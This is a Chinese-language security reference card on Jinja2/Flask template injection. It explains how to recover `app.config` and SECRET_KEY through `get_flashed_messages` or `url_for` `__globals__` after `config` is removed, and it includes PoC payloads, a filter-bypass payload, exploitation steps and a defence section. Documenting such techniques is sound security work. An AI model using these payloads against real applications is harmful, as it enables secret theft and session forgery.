---
id: web-python-ssti-jinja2-current-app-config-recovery
title: Flask config 全局被移除/禁用：经 get_flashed_messages（旧版 Flask 也可用 url_for）的 __globals__ 取 current_app.config 恢复配置读取
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-current-app-config-recovery
aliases:
- sstilabs Level 10
- config=None
- current_app.config
- url_for globals current_app
- get_flashed_messages globals
tags:
- jinja2
- ssti
- flask
- config
- current-app
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V762
  verified_at: '2026-11-14T15:40:14+08:00'
  notes: 已对照原文核对并做版本实测：Flask 2.0.3模板全局url_for=flask.helpers.url_for（模块globals含current_app，变体可用）；Flask 2.3.3实测模板url_for为Flask.url_for绑定方法（flask.app globals无current_app），{{url_for.__globals__['current_app']}}报UndefinedError，而get_flashed_messages.__globals__['current_app'].config仍回显含SECRET_KEY的Config。原卡未区分版本、且原文Level10两条payload无截图佐证，已改为分版本表述。sstilabs（Flask1.x）中两种写法应均可用但未复跑靶场。
---

## 一句话结论

当目标把 Jinja2 模板全局里的 `config` 移除（如 `set config = None` 或直接 `del`）并以「读取配置」为目标时，仍可通过 Flask 默认注入的模板全局函数 `get_flashed_messages`（较新 Flask 中仍为 `flask.helpers` 函数），或旧版 Flask 中同为 `flask.helpers.url_for` 的 `url_for`，从它们的 `__globals__` 字典取到 `current_app` 这个 LocalProxy，再访问其 `.config` 属性拿到完整应用配置（含 `SECRET_KEY` 等），从而恢复配置读取能力。

## 原理

- **Flask 默认自动注入的模板全局**：Flask 在创建 Jinja2 环境时执行 `jinja_env.globals.update(url_for=..., get_flashed_messages=..., config=..., request=..., session=..., g=...)`。只移除 `config` 时，`url_for`、`get_flashed_messages` 等函数对象仍留在模板全局里。
- **函数对象的 `__globals__` 指向其定义模块的全局命名空间**：`get_flashed_messages` 定义在 `flask.helpers`，该模块全局导入了 `current_app`，模板里 `get_flashed_messages.__globals__['current_app']` 直接取到该 LocalProxy。`url_for` 仅在 Flask 2.0.x 及更早版本中作为 `flask.helpers.url_for` 函数注入模板全局，此变体可用；Flask 2.3.3 实测模板全局 `url_for` 是 `Flask.url_for` 绑定方法（定义于 `flask.app`），其 `__globals__` 不含 `current_app`，访问会报 `UndefinedError`（sstilabs 早期 Flask 1.x 环境下两种写法均可用）。
- **`current_app` 是上下文相关的代理**：它是 `werkzeug.local.LocalProxy`，在请求处理期间（应用上下文已入栈）会把所有属性访问转发给真实的 Flask 应用对象，因此 `current_app.config` 等价于 `app.config`，返回完整配置字典。
- **为什么是「恢复」而不是新漏洞**：原本 `{{config}}` 能读配置是因为 config 被直接放入模板全局；被移除后，攻击者只是换了一个从模板全局函数对象出发的入口到达同一个 `app.config`。模板沙箱若只按名字删除了 `config` 而没有禁止对全局函数属性（`__globals__`）的访问，防护即失效。
- **影响**：Flask `config` 常含 `SECRET_KEY`（可伪造 session 提权/越权）、数据库连接串、第三方密钥等敏感值；即使不继续 RCE，也构成秘密泄露。

## 触发条件

- 存在 Jinja2/Flask SSTI。
- 模板全局的 `config`（以及 `self`）被移除或置空，但 `url_for`/`get_flashed_messages` 等 Flask 默认全局函数仍可用，且环境未拦截 `__globals__` 属性访问（未启用严格沙箱）。
- 请求处于 Flask 应用上下文中（SSTI 在请求内渲染即满足）。

## 利用步骤

1. 确认注入并观察黑名单：`{{config}}`、`{{self}}` 返回空/被拦，`{{url_for}}` 仍回显函数对象。
2. 取 current_app：优先 `{{get_flashed_messages.__globals__['current_app']}}` 回显 `<LocalProxy ...>` 或应用名；Flask 2.0.x/1.x 还可用 `{{url_for.__globals__['current_app']}}`，较新 Flask 的 url_for 是绑定方法，取不到该键。
3. 读取配置：`{{get_flashed_messages.__globals__['current_app'].config}}`（旧版 Flask 同构入口 `{{url_for.__globals__['current_app'].config}}`）。
4. 若点号/中括号/引号被拦，改用 `|attr('__globals__')|attr('__getitem__')('current_app')|attr('config')` 或 `dict|join` 拼关键字。
5. 拿到 `SECRET_KEY` 后按标准流程伪造 session（见关联卡）；或从配置中提取凭据进行后续利用。

## PoC

```jinja2
{{url_for.__globals__['current_app'].config}}
{{get_flashed_messages.__globals__['current_app'].config}}
```

在 sstilabs Level 10（`set config = None`，目标 get config）所用的 Flask 1.x/2.0 环境中，上述两条 payload 均可回显完整配置字典；Flask 2.3.3 本地实测 `get_flashed_messages` 变体仍回显含 `SECRET_KEY` 的 Config，`url_for` 变体报 `UndefinedError`。若 `__globals__` 关键字被拦，可改写为：

```jinja2
{%set a=dict(__glo=a,bals__=b)|join%}{{url_for|attr(a)|attr('__getitem__')('current_app')|attr('config')}}
```

## 变体与关联

- **入口函数变体**：`get_flashed_messages`（较新 Flask 仍有效）与旧版 Flask 的 `url_for`，以及任何被注入模板全局、其定义模块导入了 `current_app` 的 Flask 辅助函数/对象；`lipsum.__globals__` 属于 Jinja2 内置函数，其模块全局没有 `current_app`。
- **配置泄露后的利用**：`SECRET_KEY` 泄露可伪造任意 session，见 [[web-python-ssti-jinja2-adjacent-literal-flask-session-forge]] 与 [[web-python-ssti-flask-file-read-secret-key-session-forge]]；配置中的数据库/云凭据可接横向移动链。
- **关联**：[[web-python-ssti-jinja2-flask-globals-rce]]（Flask 默认注入全局清单与 globals RCE 主链）、[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]（`__globals__` 被关键字拦截时的 attr/编码绕过）。
- **边界**：使用 `SandboxedEnvironment` 并正确拦截下划线属性时该链不成立；应用上下文未激活（如在非请求线程渲染）时 `current_app` 解析会抛 RuntimeError。

## 检测与防御

- 检测：模板输入中出现 `url_for`/`get_flashed_messages` 与 `__globals__`、`current_app`、`config` 的组合；响应回显配置字典（含 `SECRET_KEY` 键名）时立即告警。
- 防御：不要以「删除模板全局 `config`」作为安全措施——应禁止用户输入进模板并使用沙箱；沙箱需同时拦截 `__globals__`/`__class__` 等下划线属性；`SECRET_KEY` 等秘密放入 KMS/环境变量而非可达对象图。
